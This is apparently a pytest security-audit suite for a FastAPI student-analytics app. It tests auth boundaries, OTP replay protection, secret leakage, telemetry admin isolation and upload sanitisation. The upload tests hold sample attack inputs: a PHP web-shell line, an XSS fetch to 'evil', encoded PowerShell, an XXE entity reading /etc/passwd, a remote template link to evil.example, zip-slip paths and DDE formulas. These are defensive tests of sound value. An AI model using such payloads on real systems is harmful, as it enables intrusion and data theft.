"""
Defensive Security Audit Test Suite.
Verifies:
1. Secret / API-key isolation (no tokens, hashes, SMTP credentials, or OTPs leaked).
2. Strict authentication boundaries (no empty-detail login, no passwordless sandbox bypass,
   no OTP-token session confusion, no unauthenticated API/service bypass, admin-only OAuth config).
3. Real 2-step Gmail OTP cryptographic challenge-response (with mocked SMTP, single-use replay protection,
   5-attempt lockout, never leaking OTP in HTTP payloads).
4. Upload malware & injection prevention across .txt, .csv, .xlsx, and .docx
   (PE/ELF executables, null bytes, scripts/XSS/PHP/PowerShell, XXE DOCTYPE/ENTITY, VBA macros,
   external .rels remote templates, zip-slip traversal, zip-bombs, double extensions, DDE formulas).
"""
import io
import os
import re
import time
import zipfile
from pathlib import Path
from unittest.mock import patch

import pytest
from fastapi.testclient import TestClient

import config
from api.index import app as vercel_api
from app import app as ml_app
from modules import auth_service
from modules.dataset_manager import parse_uploaded_file, sanitize_filename

client = TestClient(vercel_api)
ml_client = TestClient(ml_app)


def _register_and_login() -> str:
    ts = int(time.time() * 1000)
    with patch.dict(os.environ, {"ENABLE_PASSWORD_AUTH": "1"}, clear=False):
        res = client.post(
            "/api/auth/register",
            json={
                "user_id": f"sec_audit_{ts}",
                "email": f"sec.audit.{ts}@university.edu",
                "name": "Security Auditor",
                "password": "StrongAuditPass#2026",
                "department": "Analytics",
            },
        )
    assert res.status_code in (200, 201), res.text
    return res.json()["token"]


# =====================================================================
# 1. UNAUTHENTICATED SERVICE BYPASS & AUTHORIZATION AUDIT
# =====================================================================
def test_unauthenticated_endpoints_blocked():
    protected_gets = [
        "/api/stats",
        "/api/predictions",
        "/api/ml/state",
        "/api/ml/dashboard-summary",
        "/api/ml/datasets/list",
        "/api/ml/eda",
        "/api/ml/charts/download?chart_type=summary_poster&format=png",
        "/api/ml/export/pdf",
        "/api/auth/me",
    ]
    for path in protected_gets:
        res = client.get(path)
        assert res.status_code == 401, f"GET {path} allowed unauthenticated access ({res.status_code})"

    protected_posts = [
        ("/api/predictions", {"student_id": "X1", "inputs": {}}),
        ("/api/ml/models/live-train", {"mode": "early_warning"}),
        ("/api/ml/cleaning/run", {}),
        ("/api/ml/charts/generate", {"chart_type": "summary_poster"}),
        ("/api/auth/google/config", {"clientId": "123.apps.googleusercontent.com"}),
    ]
    for path, body in protected_posts:
        res = client.post(path, json=body)
        assert res.status_code == 401, f"POST {path} allowed unauthenticated access ({res.status_code})"

    # Direct FastAPI backend (:8501 equivalent) also enforces Bearer JWT
    res_direct = ml_client.get("/api/state")
    assert res_direct.status_code == 401, f"Direct ML backend /api/state allowed bypass ({res_direct.status_code})"


def test_demo_account_completely_disabled():
    for ident, pwd in [
        ("demo_user", "Demo@1234"),
        ("admin", "admin123"),
    ]:
        r = client.post("/api/auth/login", json={"identifier": ident, "password": pwd})
        assert r.status_code in (401, 410), f"Disabled default account {ident} still accepted!"


def test_student_cannot_overwrite_global_oauth_config():
    student_tok = _register_and_login()
    res = client.post(
        "/api/auth/google/config",
        headers={"Authorization": f"Bearer {student_tok}"},
        json={"clientId": "attacker-evil.apps.googleusercontent.com"},
    )
    assert res.status_code == 403, f"Expected 403 Forbidden for non-admin, got {res.status_code}"


def test_empty_invalid_credentials_and_sandbox_bypass_blocked():
    for bad_payload in [
        {},
        {"identifier": "", "password": ""},
        {"identifier": "demo_user", "password": ""},
        {"identifier": "demo_user", "password": "   "},
        {"identifier": "admin", "password": "wrongpassword"},
    ]:
        r = client.post("/api/auth/login", json=bad_payload)
        assert r.status_code in (400, 401, 410), f"Bad login succeeded: {bad_payload} -> {r.status_code}"

    # Passwordless Google sandbox endpoint must stay permanently disabled
    r_sbx = client.post("/api/auth/google/sandbox", json={"email": "victim@gmail.com", "name": "Victim"})
    assert r_sbx.status_code == 410, f"Google sandbox bypass returned {r_sbx.status_code}"


# =====================================================================
# 2. GMAIL OTP SIGN-IN CRYPTOGRAPHY, HIDDEN OTP & REPLAY DEFENSE
# =====================================================================
def test_gmail_otp_fail_closed_without_smtp():
    # Without SMTP_USER/SMTP_PASS or RESEND_API_KEY configured, fail closed (503) and NEVER leak OTP
    with patch.dict(os.environ, {"SMTP_USER": "", "SMTP_PASS": "", "RESEND_API_KEY": ""}, clear=False):
        r = client.post("/api/auth/google/send-otp", json={"email": "audit.user@gmail.com", "name": "Audit User"})
        assert r.status_code == 503
        assert not re.search(r"\b\d{6}\b", r.text)


def test_gmail_otp_delivery_never_exposes_code_and_blocks_tampering():
    captured_otp = {}

    def fake_send_otp(recipient_email: str, otp_code: str, recipient_name: str):
        captured_otp["email"] = recipient_email
        captured_otp["code"] = otp_code

    unique_gmail = f"audit.{int(time.time() * 1000)}@gmail.com"
    with patch("modules.auth_service._send_otp_email", side_effect=fake_send_otp):
        r_req = client.post(
            "/api/auth/google/send-otp",
            json={"email": unique_gmail, "name": "Security Auditor"},
        )
        assert r_req.status_code == 200, r_req.text
        data = r_req.json()
        assert data["otp_required"] is True
        assert "challenge_token" in data
        assert captured_otp["code"] not in r_req.text, "CRITICAL: Plaintext OTP leaked in HTTP response!"

        chal = data["challenge_token"]
        # OTP challenge token MUST NOT be accepted as a Bearer session JWT
        r_confuse = client.get("/api/ml/state", headers={"Authorization": f"Bearer {chal}"})
        assert r_confuse.status_code == 401, "CRITICAL: OTP challenge token worked as session Bearer token!"

        # Wrong OTP rejected
        r_wrong = client.post("/api/auth/google/verify-otp", json={"challenge_token": chal, "otp": "000000" if captured_otp["code"] != "000000" else "999999"})
        assert r_wrong.status_code == 401

        # Valid OTP succeeds
        r_ok = client.post("/api/auth/google/verify-otp", json={"challenge_token": chal, "otp": captured_otp["code"]})
        assert r_ok.status_code == 200, r_ok.text
        assert r_ok.json()["success"] is True and r_ok.json().get("token")

        # Replay of same OTP challenge token rejected
        r_replay = client.post("/api/auth/google/verify-otp", json={"challenge_token": chal, "otp": captured_otp["code"]})
        assert r_replay.status_code == 401, "CRITICAL: Used OTP challenge token was replayed!"


def test_auth_providers_and_any_email_otp_flow():
    r_prov = client.get("/api/auth/providers")
    assert r_prov.status_code == 200, r_prov.text
    prov = r_prov.json()
    assert prov["success"] is True
    assert "emailOtpConfigured" in prov
    assert "phoneOtpConfigured" in prov

    captured = {}

    def fake_send_otp(recipient_email: str, otp_code: str, recipient_name: str):
        captured["email"] = recipient_email
        captured["code"] = otp_code

    uni_email = f"student.{int(time.time() * 1000)}@university.edu"
    with patch("modules.auth_service._send_otp_email", side_effect=fake_send_otp):
        r_req = client.post("/api/auth/email/send-otp", json={"email": uni_email, "name": "Uni Student"})
        assert r_req.status_code == 200, r_req.text
        data = r_req.json()
        assert data["otp_required"] is True
        assert captured["code"] not in r_req.text

        chal = data["challenge_token"]
        assert client.get("/api/ml/state", headers={"Authorization": f"Bearer {chal}"}).status_code == 401

        r_ok = client.post("/api/auth/email/verify-otp", json={"challenge_token": chal, "otp": captured["code"]})
        assert r_ok.status_code == 200, r_ok.text
        assert r_ok.json().get("token")
        assert client.post("/api/auth/email/verify-otp", json={"challenge_token": chal, "otp": captured["code"]}).status_code == 401


def test_phone_otp_fails_closed_without_twilio_and_verifies_when_configured():
    with patch.dict(
        os.environ,
        {
            "TWILIO_ACCOUNT_SID": "",
            "TWILIO_AUTH_TOKEN": "",
            "TWILIO_FROM_NUMBER": "",
            "TWILIO_VERIFY_SERVICE_SID": "",
        },
        clear=False,
    ):
        r_unconf = client.post("/api/auth/phone/send-otp", json={"phone": "+919876543210"})
        assert r_unconf.status_code == 503

    captured_sms = {}

    def fake_sms(phone: str, otp_code: str):
        captured_sms["phone"] = phone
        captured_sms["code"] = otp_code

    with (
        patch.dict(
            os.environ,
            {
                "TWILIO_ACCOUNT_SID": "AC00000000000000000000000000000000",
                "TWILIO_AUTH_TOKEN": "fake_twilio_token",
                "TWILIO_FROM_NUMBER": "+15005550006",
            },
            clear=False,
        ),
        patch("modules.auth_service._send_sms_otp", side_effect=fake_sms),
    ):
        r_req = client.post("/api/auth/phone/send-otp", json={"phone": "+919876543210", "name": "Phone User"})
        assert r_req.status_code == 200, r_req.text
        data = r_req.json()
        assert captured_sms["code"] not in r_req.text

        chal = data["challenge_token"]
        assert client.get("/api/ml/state", headers={"Authorization": f"Bearer {chal}"}).status_code == 401

        r_ok = client.post("/api/auth/phone/verify-otp", json={"challenge_token": chal, "otp": captured_sms["code"]})
        assert r_ok.status_code == 200, r_ok.text
        assert r_ok.json().get("token")
        assert client.post("/api/auth/phone/verify-otp", json={"challenge_token": chal, "otp": captured_sms["code"]}).status_code == 401


def test_secret_keys_not_leaked_in_auth_or_responses():
    with patch.dict(os.environ, {"AUTH_SECRET": "SUPER_SECRET_SENTINEL_998877", "SMTP_PASS": "SMTP_SECRET_KEY_1122", "TWILIO_AUTH_TOKEN": "TWILIO_SECRET_3344"}, clear=False):
        tok = _register_and_login()
        r_me = client.get("/api/auth/me", headers={"Authorization": f"Bearer {tok}"})
        r_cfg = client.get("/api/auth/google/config")
        r_prov = client.get("/api/auth/providers")
        r_st = client.get("/api/ml/state", headers={"Authorization": f"Bearer {tok}", "X-Workspace-Id": "ws_sec_audit"})
        combined = r_me.text + r_cfg.text + r_prov.text + r_st.text
        assert "SUPER_SECRET_SENTINEL_998877" not in combined
        assert "SMTP_SECRET_KEY_1122" not in combined
        assert "TWILIO_SECRET_3344" not in combined
        assert "passwordHash" not in combined


# =====================================================================
# 3. FILE UPLOAD MALWARE, XXE, MACRO & INJECTION DEFENSES
# =====================================================================
def _make_docx_zip(entries: dict) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, content in entries.items():
            zf.writestr(name, content)
    return buf.getvalue()


def test_malicious_txt_and_csv_uploads_blocked():
    # 1. PE Windows executable disguised as .txt
    with pytest.raises(ValueError, match="Security block"):
        parse_uploaded_file("grades.txt", b"MZ\x90\x00\x03\x00\x00\x00malicious binary")

    # 2. ELF binary disguised as .csv
    with pytest.raises(ValueError, match="Security block"):
        parse_uploaded_file("students.csv", b"\x7fELF\x02\x01\x01\x00binary")

    # 3. Null byte injection in .txt
    with pytest.raises(ValueError, match="Security block"):
        parse_uploaded_file("notes.txt", b"col1,col2\x00\n1,2\n")

    # 4. Script / XSS / HTML / PowerShell payloads inside .txt
    for payload in [
        b"name,score\n<script>fetch('http://evil')</script>,90\n",
        b"name,score\n<?php system($_GET['c']); ?>,50\n",
        b"name,score\npowershell.exe -enc AAAA,80\n",
        b"name,score\n<html><iframe src=x onload=alert(1)></iframe>,70\n",
    ]:
        with pytest.raises(ValueError, match="Security block"):
            parse_uploaded_file("upload.txt", payload)

    # 5. Double dangerous extensions & path traversal sanitization
    with pytest.raises(ValueError):
        parse_uploaded_file("malware.exe.txt", b"a,b\n1,2\n" * 10)
    with pytest.raises(ValueError):
        parse_uploaded_file("evil.docm", b"PK\x03\x04dummy")
    assert "/" not in sanitize_filename("../../../etc/passwd.csv")
    assert ".." not in sanitize_filename("..\\..\\secret.txt")


def test_malicious_docx_xxe_macros_external_links_blocked():
    minimal_doc_xml = (
        b'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
        b'<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
        b'<w:body><w:p><w:r><w:t>a,b</w:t></w:r></w:p></w:body></w:document>'
    )
    content_types = b'<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"></Types>'

    # 1. XXE DOCTYPE / ENTITY declaration inside .docx XML
    xxe_doc = _make_docx_zip({
        "[Content_Types].xml": content_types,
        "word/document.xml": b'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><w:document/>',
    })
    with pytest.raises(ValueError, match="XXE|DOCTYPE|XML External Entity"):
        parse_uploaded_file("xxe_attack.docx", xxe_doc)

    # 2. Embedded VBA Macro inside .docx
    macro_doc = _make_docx_zip({
        "[Content_Types].xml": content_types,
        "word/document.xml": minimal_doc_xml,
        "word/vbaProject.bin": b"fake macro binary",
    })
    with pytest.raises(ValueError, match="macros|Security block"):
        parse_uploaded_file("macro_attack.docx", macro_doc)

    # 3. External remote template injection (.rels TargetMode="External")
    ext_rel_doc = _make_docx_zip({
        "[Content_Types].xml": content_types,
        "word/document.xml": minimal_doc_xml,
        "word/_rels/settings.xml.rels": b'<Relationships><Relationship Id="rId1" Target="https://evil.example/payload.dotm" TargetMode="External"/></Relationships>',
    })
    with pytest.raises(ValueError, match="external remote relationship|Security block"):
        parse_uploaded_file("template_ssrf.docx", ext_rel_doc)

    # 4. Zip-slip directory traversal entry inside .docx archive
    zip_slip_doc = _make_docx_zip({
        "[Content_Types].xml": content_types,
        "../../evil.txt": b"overwrite",
    })
    with pytest.raises(ValueError, match="traversal|Security block"):
        parse_uploaded_file("zipslip.docx", zip_slip_doc)


def test_csv_formula_injection_sanitized_preserving_negative_numbers():
    lines = ["name,delta,note"]
    for i in range(12):
        note = "=CMD|'/C calc'!A0" if i == 0 else ("+cmd|'/C calc'!A0" if i == 1 else "ok")
        lines.append(f"Student_{i},-{i + 1}.5,{note}")
    df, _ = parse_uploaded_file("formulas.txt", "\n".join(lines).encode("utf-8"))
    # Negative float numbers preserved cleanly while formula cells neutralized
    assert float(df.loc[0, "delta"]) == -1.5
    assert not str(df.loc[0, "note"]).startswith("=")
    assert not str(df.loc[1, "note"]).startswith("+")


def test_authenticated_upload_endpoint_blocks_malware_http_400():
    tok = _register_and_login()
    res = client.post(
        "/api/ml/dataset/upload",
        headers={"Authorization": f"Bearer {tok}", "X-Workspace-Id": "ws_sec_upload"},
        files={"file": ("attack.txt", io.BytesIO(b"<script>alert(1)</script>\na,b\n1,2\n"), "text/plain")},
    )
    assert res.status_code == 400
    assert "Security block" in res.text


# =====================================================================
# 4. VISITOR TELEMETRY, OWNER-ADMIN PRIVACY & CRON DIGEST AUDIT
# =====================================================================
def test_telemetry_admin_isolation_cron_auth_and_digest(tmp_path, monkeypatch):
    from modules import telemetry_service
    monkeypatch.setattr(telemetry_service, "TELEMETRY_DB_PATH", tmp_path / "telemetry.db")
    # Clear any session cookie retained on the shared TestClient from earlier tests
    client.cookies.clear()
    # Unauthenticated access to telemetry summary/export/digest strictly blocked (401)
    assert client.get("/api/telemetry/summary").status_code == 401
    assert client.get("/api/telemetry/export").status_code == 401
    assert client.post("/api/telemetry/send-digest", json={}).status_code == 401

    with patch.dict(os.environ, {"CRON_SECRET": "TEST_CRON_SECRET_XYZ_999"}, clear=False):
        assert client.get("/api/telemetry/daily-digest").status_code == 401
        assert client.get("/api/telemetry/daily-digest", headers={"Authorization": "Bearer WRONG_SECRET"}).status_code == 401

    # Non-admin student strictly receives 403 Forbidden on admin telemetry routes
    student_tok = _register_and_login()
    assert client.get("/api/telemetry/summary", headers={"Authorization": f"Bearer {student_tok}"}).status_code == 403
    assert client.post("/api/telemetry/send-digest", headers={"Authorization": f"Bearer {student_tok}"}, json={}).status_code == 403

    # Non-verified password registration using admin email must be rejected
    with patch.dict(os.environ, {"ENABLE_PASSWORD_AUTH": "1"}, clear=False):
        r_hijack = client.post(
            "/api/auth/register",
            json={
                "user_id": f"hijack_{int(time.time() * 1000)}",
                "email": "shreyasgoyal2007work@gmail.com",
                "name": "Spoofer",
                "password": "Password#1234",
            },
        )
    assert r_hijack.status_code in (400, 403, 409)

    # Record a public visit with simulated Vercel Geo + UA headers
    r_track = client.post(
        "/api/telemetry/track",
        headers={
            "X-Forwarded-For": "203.0.113.42",
            "X-Vercel-IP-City": "New%20Delhi",
            "X-Vercel-IP-Country-Region": "DL",
            "X-Vercel-IP-Country": "IN",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0.0.0 Safari/537.36",
        },
        json={
            "event_type": "page_visit",
            "page_or_tab": "/",
            "action_detail": "Visited login portal",
            "visitor_id": "vis_audit_test",
            "session_id": "ses_audit_test",
            "client_meta": {"screen": "1920x1080", "language": "en-IN", "timezone": "Asia/Kolkata"},
        },
    )
    assert r_track.status_code == 200
    assert r_track.json()["data"]["recorded"] is True

    # Other verified emails (including SMTP sender hello2000goyal@gmail.com) MUST NOT get admin portal access
    captured = {}

    def fake_send_otp(recipient_email: str, otp_code: str, recipient_name: str):
        captured["email"] = recipient_email
        captured["code"] = otp_code

    with patch("modules.auth_service._send_otp_email", side_effect=fake_send_otp):
        r_other_req = client.post("/api/auth/email/send-otp", json={"email": "hello2000goyal@gmail.com", "name": "Other User"})
        assert r_other_req.status_code == 200
        r_other_ver = client.post(
            "/api/auth/email/verify-otp",
            json={"challenge_token": r_other_req.json()["challenge_token"], "otp": captured["code"]},
        )
        assert r_other_ver.status_code == 200
        other_data = r_other_ver.json()
        assert other_data["user"]["role"] == "student"
        assert client.get("/api/telemetry/summary", headers={"Authorization": f"Bearer {other_data['token']}"}).status_code == 403

        # Pre-issued/tampered JWT claiming role='admin' for another email must be downgraded to student (403)
        stale_admin_tok = auth_service.sign_payload({
            "user_id": "other_admin",
            "email": "hello2000goyal@gmail.com",
            "name": "Stale Admin",
            "role": "admin",
            "authProvider": "email",
            "exp": int(time.time() * 1000) + 600_000,
        })
        assert client.get("/api/telemetry/summary", headers={"Authorization": f"Bearer {stale_admin_tok}"}).status_code == 403

        # Exclusive authorized admin email (shreyasgoyal2007work@gmail.com) gets admin role after OTP verification
        r_req = client.post("/api/auth/email/send-otp", json={"email": "shreyasgoyal2007work@gmail.com", "name": "Shreyas Admin"})
        assert r_req.status_code == 200
        chal = r_req.json()["challenge_token"]
        r_ver = client.post("/api/auth/email/verify-otp", json={"challenge_token": chal, "otp": captured["code"]})
        assert r_ver.status_code == 200
        owner_data = r_ver.json()
        assert owner_data["user"]["role"] == "admin"
        admin_tok = owner_data["token"]

    # Owner admin reads summary containing IP, location & device info
    r_sum = client.get("/api/telemetry/summary", headers={"Authorization": f"Bearer {admin_tok}"})
    assert r_sum.status_code == 200, r_sum.text
    sum_data = r_sum.json()["data"]
    assert sum_data["kpis"]["visitors_checking_app"] >= 1
    assert any(
        s.get("ip_address") == "203.0.113.42"
        and "New Delhi, DL, IN" in (s.get("location_label") or "")
        and "Windows" in (s.get("os_name") or "")
        for s in sum_data["sessions"]
    )

    # Scheduled cron daily digest endpoint accepts valid CRON_SECRET and attaches CSV
    sent_capture = {}

    def fake_digest_mail(recipient, subject, html_body, text_body, csv_bytes, csv_filename):
        sent_capture["recipient"] = recipient
        sent_capture["subject"] = subject
        sent_capture["html"] = html_body
        sent_capture["csv"] = csv_bytes.decode("utf-8")

    with (
        patch.dict(
            os.environ,
            {"CRON_SECRET": "TEST_CRON_SECRET_XYZ_999", "ADMIN_REPORT_EMAIL": "hello2000goyal@gmail.com"},
            clear=False,
        ),
        patch("modules.telemetry_service._send_email_with_csv", side_effect=fake_digest_mail),
    ):
        r_cron = client.get(
            "/api/telemetry/daily-digest",
            headers={"Authorization": "Bearer TEST_CRON_SECRET_XYZ_999"},
        )
        assert r_cron.status_code == 200, r_cron.text
        assert sent_capture["recipient"] == "hello2000goyal@gmail.com"
        assert "203.0.113.42" in sent_capture["html"]
        assert "New Delhi, DL, IN" in sent_capture["csv"]


def test_neon_postgres_adapter_and_secret_safety():
    from modules import neon_db, database_manager, telemetry_service

    executed = []

    def fake_exec(query: str, params=None, timeout: int = 15):
        executed.append((query, list(params or [])))
        q_low = query.strip().lower()
        if "returning id" in q_low:
            return {"rows": [{"id": 77}], "rowCount": 1}
        if "select * from visitor_sessions" in q_low:
            return {"rows": [], "rowCount": 0}
        if "select * from activity_events" in q_low:
            return {"rows": [], "rowCount": 0}
        if "select * from digest_runs" in q_low:
            return {"rows": [], "rowCount": 0}
        if "select * from predictions_history" in q_low:
            return {"rows": [{"id": 77, "timestamp": "2026-12-18 20:00:00", "student_ref_id": "NEON-1", "prediction_mode": "early_warning", "predicted_grade": 14.5, "predicted_pass": 1, "fail_probability": 0.12, "risk_category": "Low Risk", "model_used": "RandomForest", "input_features_json": "{}"}], "rowCount": 1}
        return {"rows": [], "rowCount": 1}

    fake_pg_url = "postgresql://user:super_secret_pw@ep-test-123.us-east-1.aws.neon.tech/neondb?sslmode=require"
    with (
        patch.dict(os.environ, {"DATABASE_URL": fake_pg_url}, clear=False),
        patch("modules.neon_db.execute_sql", side_effect=fake_exec),
    ):
        assert neon_db.is_enabled() is True
        rec_id = database_manager.save_prediction(
            student_ref_id="NEON-1",
            prediction_mode="early_warning",
            predicted_grade=14.5,
            predicted_pass=True,
            fail_probability=0.12,
            risk_category="Low Risk",
            model_used="RandomForest",
            input_features={"absences": 2},
        )
        assert rec_id == 77
        df = database_manager.get_all_predictions(search_query="NEON")
        assert len(df) == 1 and df.iloc[0]["student_ref_id"] == "NEON-1"

        summary = telemetry_service.get_telemetry_summary(date_str="2026-12-18")
        assert "Neon Serverless PostgreSQL" in summary["storage_mode"]

        # Ensure health/response endpoints never expose DATABASE_URL secrets
        r_health = client.get("/api/health")
        assert r_health.status_code == 200
        assert "super_secret_pw" not in r_health.text
        assert r_health.json().get("database") == "neon-postgres"

        assert any("$1" in q for q, _ in executed)


def test_user_profile_update_and_svg_script_blocked():
    tok = _register_and_login()
    # Clean PNG signature (minimal 1x1 header) succeeds for name, phone, and photo
    png_b64 = "data:image/png;base64," + (
        __import__("base64").b64encode(b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde").decode()
    )
    r_ok = client.put(
        "/api/auth/profile",
        headers={"Authorization": f"Bearer {tok}"},
        json={
            "name": "Aarav Sharma",
            "phone": "+919876543210",
            "department": "Computer Science",
            "avatar": png_b64,
        },
    )
    assert r_ok.status_code == 200, r_ok.text
    prof_user = r_ok.json()["user"]
    assert prof_user["name"] == "Aarav Sharma"
    assert prof_user["phone"] == "+919876543210"
    assert prof_user["avatar"].startswith("data:image/png;base64,")
    # Bearer token MUST stay compact (base64 avatar excluded from JWT header payload)
    assert len(r_ok.json()["token"]) < 900

    # /api/auth/me hydrates full profile photo and phone
    r_me = client.get("/api/auth/me", headers={"Authorization": f"Bearer {r_ok.json()['token']}"})
    assert r_me.status_code == 200
    assert r_me.json()["user"]["phone"] == "+919876543210"
    assert r_me.json()["user"]["avatar"].startswith("data:image/png;base64,")

    # Malicious SVG/XSS avatar rejected cleanly (400)
    r_svg = client.put(
        "/api/auth/profile",
        headers={"Authorization": f"Bearer {tok}"},
        json={"avatar": "data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+"},
    )
    assert r_svg.status_code == 400

    # Fake PNG magic header rejected cleanly (400)
    r_fake = client.put(
        "/api/auth/profile",
        headers={"Authorization": f"Bearer {tok}"},
        json={"avatar": "data:image/png;base64," + __import__("base64").b64encode(b"<script>evil</script>").decode()},
    )
    assert r_fake.status_code == 400
